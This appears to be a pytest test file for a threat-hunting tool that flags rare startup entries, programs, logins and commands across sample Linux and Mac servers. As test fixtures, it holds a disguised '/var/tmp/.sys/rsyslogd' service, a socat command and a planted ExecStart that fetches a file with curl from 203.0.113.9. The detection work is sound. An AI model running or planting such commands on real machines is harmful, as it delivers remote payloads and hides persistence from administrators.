"""Hunting on Macs and Linux servers (plan, v3.8): each plant is found, and its everyday twin is quiet or comes later. The machines are examples/sample-servers."""

import json
import re
import sys
import time
from pathlib import Path

import pytest
from test_console_navigation import _open, _serve, browser  # noqa: F401  (browser is a fixture)
from typer.testing import CliRunner

from afa import hunting, linux, opening, serverhunt
from afa.case_tools import case_hunt, case_rare_items
from afa.cli import app
from afa.collecting import Refused
from afa.correlate import open_case
from afa.investigating import asked
from afa.report import render_case_html, render_hunt_terminal, render_stack_html

ROOT = Path(__file__).resolve().parent.parent
SAMPLE = ROOT / "examples" / "sample-servers"
sys.path.insert(0, str(ROOT / "examples"))
import make_sample_servers as made  # noqa: E402

DEBIAN = "Linux servers, Debian and Ubuntu"


@pytest.fixture(scope="module")
def result():
    return case_hunt(open_case([], linux=linux.load(SAMPLE)))["servers"]


def of(r, kind, **want):
    return [i for i in r["items"] if i["kind"] == kind and all(i.get(k) == v for k, v in want.items())]


def fleet(tmp_path, *files):
    """A folder with these made-up servers: (number, what changes in its text)."""
    for n, change in files:
        (tmp_path / f"app-{n:02d}.afa").write_text(change(made.linux_server(n)), encoding="utf-8", newline="\n")
    return case_hunt(open_case([], linux=linux.load(tmp_path)))["servers"]


def same(text):
    return text


def renumbered(text):
    return re.sub(r"\nZ \d+\n$", lambda m: f"\nZ {len(re.findall('^S ', text, re.M))}\n", text)


class TestThePlantsAndTheirTwins:
    def test_a_start_entry_with_the_name_of_all_and_another_program(self, result):
        i = result["items"][0]                      # the most telling of all
        assert i["kind"] == serverhunt.RARE and i["host"] == "app-07" and serverhunt.OTHER in i["signs"] and "/var/tmp/.sys/rsyslogd" in i["statement"] and "1 of 8 machines" in i["statement"]
        starts = [x for x in of(result, serverhunt.RARE, thing="start") if x["group"] == DEBIAN]
        assert len(starts) == 1                     # app.service holds each server's own name and one of three versions, and is the same everywhere

    def test_programs_ports_keys_packages_and_profiles(self, result):
        assert {(i["thing"], i["host"]) for i in of(result, serverhunt.RARE)} == {("start", "app-07"), ("program", "app-07"), ("port", "app-07"), ("key", "app-07"), ("package", "app-04"), ("start", "mac-06"), ("program", "mac-06"), ("profile", "mac-06")}
        assert result["items"][-1]["thing"] == "package"             # a server's own job comes last

    def test_a_command_typed_on_one_server(self, result):
        assert [(i["host"], i["name"]) for i in of(result, serverhunt.COMMAND)] == [("app-05", "socat")]

    def test_logins(self, result):
        hour, = of(result, serverhunt.HOUR)
        assert hour["account"] == "ann" and hour["hosts"] == ["app-01"] and "02:40" in hour["statement"] and hour["signs"]             # ben works at all hours
        order = [i["account"] for i in of(result, serverhunt.SPREAD)]
        assert order[0] == "svc_sync" and "backup" in order[1:] and "on no other day here" in of(result, serverhunt.SPREAD)[0]["statement"]
        knock, = of(result, serverhunt.FAILED)
        assert knock["address"] == "10.0.4.77" and knock["hosts"] == ["app-02", "app-03"]                 # the internet's knocking is counted and is no lead
        assert "4 address(es) outside with many" in next(t for t in result["tests"] if t["name"] == "Rejected logins")["on"]

    def test_everything_is_a_lead_that_says_what_it_needs(self, result):
        assert all(i["level"] == "lead" and not i["technique"] and i["needs"] and i["evidence"] and i["caveat"] for i in result["items"])

    def test_the_sample_is_what_its_script_makes(self, tmp_path):
        made.main(tmp_path)
        assert {p.name: p.read_bytes() for p in tmp_path.iterdir()} == {p.name: p.read_bytes() for p in SAMPLE.iterdir()}


class TestWhatIsNotKnown:
    def test_tests_without_data_are_thin_and_name_what_is_missing(self, result):
        for g in result["groups"]:
            rows = [t for t in result["tests"] if t["group"] == g["group"]]
            assert len(rows) == 15 and {t["family"] for t in rows} == {"Frequency", "Time series", "Anomaly detection", "Clustering"}
            thin = {t["name"]: t["needs"] for t in rows if t["state"] == "thin"}
            assert {"Steady connections", "Large transfers", "Direction of traffic", "Traffic in every hour"} <= set(thin) and all(thin.values())

    def test_too_few_of_a_kind(self, tmp_path):
        r = fleet(tmp_path, *((n, same) for n in (1, 5, 6, 7)))
        assert not of(r, serverhunt.RARE) and not of(r, serverhunt.COMMAND) and "too few to compare" in str(r["notes"]) and "not a clean result" in str(r["notes"])
        assert next(t for t in r["tests"] if t["name"] == "Rare items")["state"] == "thin"

    def test_families_are_not_mixed(self, tmp_path):
        rocky = lambda t: t.replace("Debian GNU/Linux 12 (bookworm)", "Rocky Linux 9.4 (Blue Onyx)")          # noqa: E731
        r = fleet(tmp_path, *((n, rocky if n in (6, 7, 8) else same) for n in range(1, 9)))
        assert {g["group"]: len(g["hosts"]) for g in r["groups"]} == {DEBIAN: 5, "Linux servers, Red Hat and its relatives": 3}
        assert not [i for i in of(r, serverhunt.RARE) if i["host"] == "app-07"]

    @pytest.mark.parametrize("change, why", [(lambda t: t.replace("|uid 0\n|self", "|uid 1000\n|self", 1), "without root"), (lambda t: t[:t.rindex("\nZ ") + 1], "not whole"),
                                             (lambda t: re.sub(r"(S text live:processes\n(?:\|.*\n)*)E read ", r"\1E partial it was cut", t), "it was cut")])
    def test_a_list_that_is_not_whole_counts_for_nobody(self, tmp_path, change, why):
        r = fleet(tmp_path, *((n, change if n == 7 else same) for n in range(1, 9)))
        assert why in str(r["notes"]) and not [i for i in of(r, serverhunt.RARE, thing="program") if i["host"] == "app-07"]
        assert "7 of" not in str(of(r, serverhunt.RARE, thing="package")) and next(t for t in r["tests"] if t["name"] == "Rare items")["on"].count("running programs on 7") == 1

    def test_an_older_collection_has_no_list_of_packages(self, tmp_path):
        older = lambda t: renumbered(re.sub(r"S text live:installed\n(?:\|.*\n)*E read \n", "", t))         # noqa: E731
        r = fleet(tmp_path, *((n, older) for n in range(1, 9)))
        assert any("packages: only 0 of 8 lists are whole" in n and "does not hold it" in n for n in r["notes"]) and not of(r, serverhunt.RARE, thing="package")

    def test_nothing_unusual_is_said_with_its_reach(self, tmp_path):
        quiet = lambda t: re.sub(r"(S text file:/var/log/auth.log\n)(?:\|.*\n)*", r"\1", t)            # noqa: E731
        plain = made.linux_server(8)
        for n in range(1, 7):
            (tmp_path / f"s{n}.afa").write_text(quiet(plain).replace("app-08", f"app-{n:02d}"), encoding="utf-8", newline="\n")
        r = case_hunt(open_case([], linux=linux.load(tmp_path)))["servers"]
        assert r["count"] == 0 and "Nothing stood out in what was compared, on Linux servers" in r["quiet"]
        assert case_hunt(open_case([], linux=linux.load(tmp_path / "s1.afa")))["servers"]["count"] == 0


class TestSecretsAndHostility:
    def test_a_password_in_a_line_is_never_shown(self, tmp_path):
        def secret(t):
            return t.replace("|ExecStart=/var/tmp/.sys/rsyslogd -n", "|ExecStart=/opt/x/agent --token Hunter2pw").replace("|socat TCP", "|socat Hunter2pw TCP").replace("|tail -n 200 /var/log/syslog", "|Hunter2pw")
        files = [(n, secret) for n in range(1, 9)]
        r = fleet(tmp_path, *files)
        assert of(r, serverhunt.RARE, thing="start") and "Hunter2pw" not in json.dumps(r)
        case = open_case([], linux=linux.load(tmp_path))
        assert "Hunter2pw" not in json.dumps(case.campaign, default=str) and not any("Hunter2pw" in str(x.lists) + str(x.commands) for x in case.servers.values())

    def test_two_lines_that_differ_only_in_a_hidden_word_are_two(self):
        a, b = (serverhunt.row("start", "/etc/systemd/system/a.service", f"/opt/a --key {k}", "x", "h", linux._show, linux.signs, lambda p: False) for k in ("one", "two"))
        assert a["what"] == b["what"] and a["keys"] != b["keys"]

    def test_what_is_the_same_on_every_machine(self):
        same = lambda *pairs: len({serverhunt.level(t, h) for t, h in pairs}) == 1          # noqa: E731
        assert same(("/opt/app/2.1.0/bin/app --host web-01", "web-01"), ("/opt/app/2.2.1/bin/app --host web-02", "web-02")) and same(("/home/ann/x", ""), ("/home/ben/x", "")) and same(("/snap/core20/1974/bin/x", ""), ("/snap/core20/2015/bin/x", ""))
        assert not same(("curl http://203.0.113.9/a", ""), ("curl http://203.0.113.8/a", "")) and not same(("/Users/Shared/a", ""), ("/Users/ann/a", "")) and not same(("/opt/a/x", ""), ("/opt/b/x", ""))
        high = [serverhunt.row("port", f"app on tcp {p}", "", "", "h", str, lambda t: (), bool)["keys"] for p in (49152, 51000, 8080)]
        assert high[0] == high[1] != high[2]

    @pytest.mark.parametrize("name, odd", [("/etc/systemd/system/qzxvbnmkrt.service", True), ("com.k3j9x2q7w1zb.plist", True), ("/tmp/a8f3k2j5h9d1x", True), ("/usr/lib/systemd/system/dbus-org.freedesktop.timesync1.service", False),
                                           ("/usr/sbin/nginx", False), ("snap.lxd.daemon.unix.socket", False), ("/usr/bin/x86_64-linux-gnu-gcc-12", False), ("docker-3f4a9c0d1e2b3f4a.scope", False), ("homebrew.mxcl.postgresql@16.plist", False)])
    def test_names_that_look_random(self, name, odd):
        assert serverhunt._random(name) == odd

    def test_many_machines_and_long_histories(self, tmp_path):
        more = "\n".join(f"|systemctl status app-{n} --lines {n}" for n in range(20_000))
        for n in range(1, 9):
            (tmp_path / f"{n}.afa").write_text(made.linux_server(n).replace("|ls -la /opt/app", more), encoding="utf-8", newline="\n")
        case = open_case([], linux=linux.load(tmp_path))
        began = time.monotonic()
        case_hunt(case)
        assert time.monotonic() - began < 30


class TestInTheCase:
    def test_beside_windows_machines(self):
        case = open_case("examples/sample-case", linux=linux.load(SAMPLE))
        alone, both = case_hunt(open_case("examples/sample-case")), case_hunt(case)
        assert alone["items"] == both["items"] and not alone["servers"]["present"] and both["servers"]["count"] == 15
        assert case_hunt(case, host="web-01")["servers"]["present"] is False
        only = case_hunt(case, host="app-07")
        assert not only["reach"] and {h for i in only["servers"]["items"] for h in [*i["hosts"]]} >= {"app-07"} and all("app-07" in i["hosts"] for i in only["servers"]["items"]) and {t["group"] for t in only["servers"]["tests"]} == {DEBIAN}
        plain = open_case("examples/sample-case", linux=linux.load(SAMPLE)).campaign
        for k in ("pivot_chain", "entry_host", "root_cause", "confidence", "attack"):            # a lead changes nothing
            assert case.campaign[k] == plain[k]
        rare = case_rare_items(case)["servers"]
        assert {i["kind"] for i in rare["items"]} == {serverhunt.RARE} and rare["count"] == len(rare["items"]) == 8

    def test_what_a_strong_lead_leads_to(self, tmp_path):
        r = fleet(tmp_path, *((n, (lambda t: t.replace("|ExecStart=/var/tmp/.sys/rsyslogd -n", "|ExecStart=/usr/bin/curl -o /tmp/a http://203.0.113.9/a")) if n == 7 else same) for n in range(1, 9)))
        f = hunting.follow({"items": [], "servers": r})
        assert [h["host"] for h in f["hosts"]] == ["10.0.4.77"] and [i["value"] for i in f["indicators"]] == ["203.0.113.9"]          # a rejected login or a rare package alone leads nowhere

    def test_reports_and_commands(self, tmp_path):
        case = open_case([], linux=linux.load(SAMPLE))
        page = render_case_html({**case.campaign, "hunt": case_hunt(case)})
        assert "Hunting on Macs and Linux servers" in page and "not possible here" in page and "svc_sync" in page
        assert "login key" in render_stack_html(case_rare_items(case)) and render_hunt_terminal(case_hunt(case)).startswith("MACS AND LINUX SERVERS")
        run = CliRunner().invoke(app, ["hunt", "--linux", str(SAMPLE), "--follow", str(tmp_path / "f")])
        assert run.exit_code == 0 and "THE TESTS FOR MACS" in run.output and "10.0.4.77" in (tmp_path / "f" / "follow.json").read_text()
        assert CliRunner().invoke(app, ["stack", "--linux", str(SAMPLE)]).exit_code == 0

    def test_a_hunt_takes_servers_and_macs(self):
        want = {"kind": "hunt", "scope": "web-01", "linux": "admin@app-01", "macos": "admin@mac-01", "nothing_excluded": True, "by": "A"}
        got = asked(want)
        assert got["kind"] == "hunt" and [(r["system"], r["host"]) for r in got["servers"]["rows"]] == [("linux", "app-01"), ("macos", "mac-01")]
        with pytest.raises(Refused, match="An OU"):
            asked({**want, "nothing_excluded": False, "exclude": "OU=OT,DC=corp,DC=example"})
        with pytest.raises(Refused, match="scope"):
            asked({**want, "scope": ""})

    @pytest.mark.parametrize("width", [1280, 390])
    def test_the_pages(self, browser, width):  # noqa: F811
        server, url = _serve(opening.read_case({"linux": [str(SAMPLE)]}))
        try:
            page = _open(browser, url + "#c_hunt", width=width, height=900)
            page.wait_for_selector("#hunt .find")
            assert page.locator("#hunt .find").count() == 15 and page.locator("[data-tests]").count() == 2 and "Every test for Macs (15" in page.inner_text("#hunt")
            page.click("[data-tests='Macs'] summary")
            assert "Not possible here" in page.inner_text("[data-tests='Macs']") and page.evaluate("document.documentElement.scrollWidth") <= width
            page.select_option("#hunt-host", "app-05")
            page.wait_for_function("document.querySelectorAll('#hunt .find').length && document.querySelectorAll('#hunt .find').length < 15")
            page.evaluate("show('c_rare')")
            page.wait_for_selector("#rare .find")
            assert page.locator("#rare .find").count() == 8 and page.evaluate("document.documentElement.scrollWidth") <= width and not page.errors
            page.context.close()
        finally:
            server.should_exit = True
